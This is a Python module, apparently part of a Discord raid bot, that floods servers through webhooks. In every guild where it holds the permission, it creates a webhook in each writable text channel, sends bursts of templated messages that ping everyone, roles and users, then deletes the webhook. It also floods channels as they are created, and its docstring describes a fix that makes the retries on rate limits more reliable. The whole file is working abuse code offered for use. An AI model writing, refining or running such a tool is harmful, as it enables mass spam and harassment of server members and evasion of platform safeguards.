"""
webhook.py — webhook create/spam/delete flood.

The original implementation passed a coroutine object into the retry
wrapper and awaited it twice on a 429, which raises RuntimeError. This
version passes a callable so every retry builds a fresh coroutine, and
runs channels through a bounded pool.
"""

from __future__ import annotations

import asyncio

import discord

from core import FAILED, bounded_map, call, log, pick, render
from settings import TOKEN, format_webhook_name, get_webhook_messages

TAG = "[WEBHOOK]"
POOL = get_webhook_messages()
BURST = 30
MENTIONS = discord.AllowedMentions(everyone=True, roles=True, users=True)

intents = discord.Intents.all()
bot = discord.Client(intents=intents)


async def flood_channel(channel: discord.TextChannel) -> int:
    hook = await call(
        lambda: channel.create_webhook(name=format_webhook_name()[:80]), label=TAG
    )
    if hook is FAILED:
        return 0

    sent = 0
    for index in range(BURST):
        result = await call(
            lambda slot=index: hook.send(
                content=render(pick(POOL), slot),
                username=format_webhook_name()[:80],
                allowed_mentions=MENTIONS,
            ),
            label=TAG,
        )
        if result is not FAILED:
            sent += 1
    await call(lambda: hook.delete(), label=TAG)
    return sent


async def flood_guild(guild: discord.Guild) -> int:
    me = guild.me
    if me is None or not me.guild_permissions.manage_webhooks:
        log(TAG, f"{guild.id}: no manage_webhooks permission")
        return 0
    channels = [
        channel
        for channel in guild.channels
        if isinstance(channel, discord.TextChannel)
        and channel.permissions_for(me).send_messages
    ]
    if not channels or not POOL:
        return 0
    log(TAG, f"{guild.id}: {len(channels)} channels")
    sent, _ = await bounded_map(
        flood_channel,
        channels,
        concurrency=32,
        label=f"{TAG} flood",
        progress_every=10,
    )
    return sent


@bot.event
async def on_ready() -> None:
    log(TAG, f"{bot.user} ready | templates={len(POOL)}")
    if not POOL:
        log(TAG, "no webhook_messages configured — skipping")
        return
    total = 0
    for guild in list(bot.guilds):
        try:
            total += await flood_guild(guild)
            await asyncio.sleep(1.0)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            log(TAG, f"{guild.id}: {exc}")
    log(TAG, f"done — {total} webhook messages")


@bot.event
async def on_guild_channel_create(channel: discord.abc.GuildChannel) -> None:
    if isinstance(channel, discord.TextChannel) and POOL:
        asyncio.create_task(flood_channel(channel))


if __name__ == "__main__":
    if not TOKEN:
        log(TAG, "no token configured")
        raise SystemExit(1)
    bot.run(TOKEN)
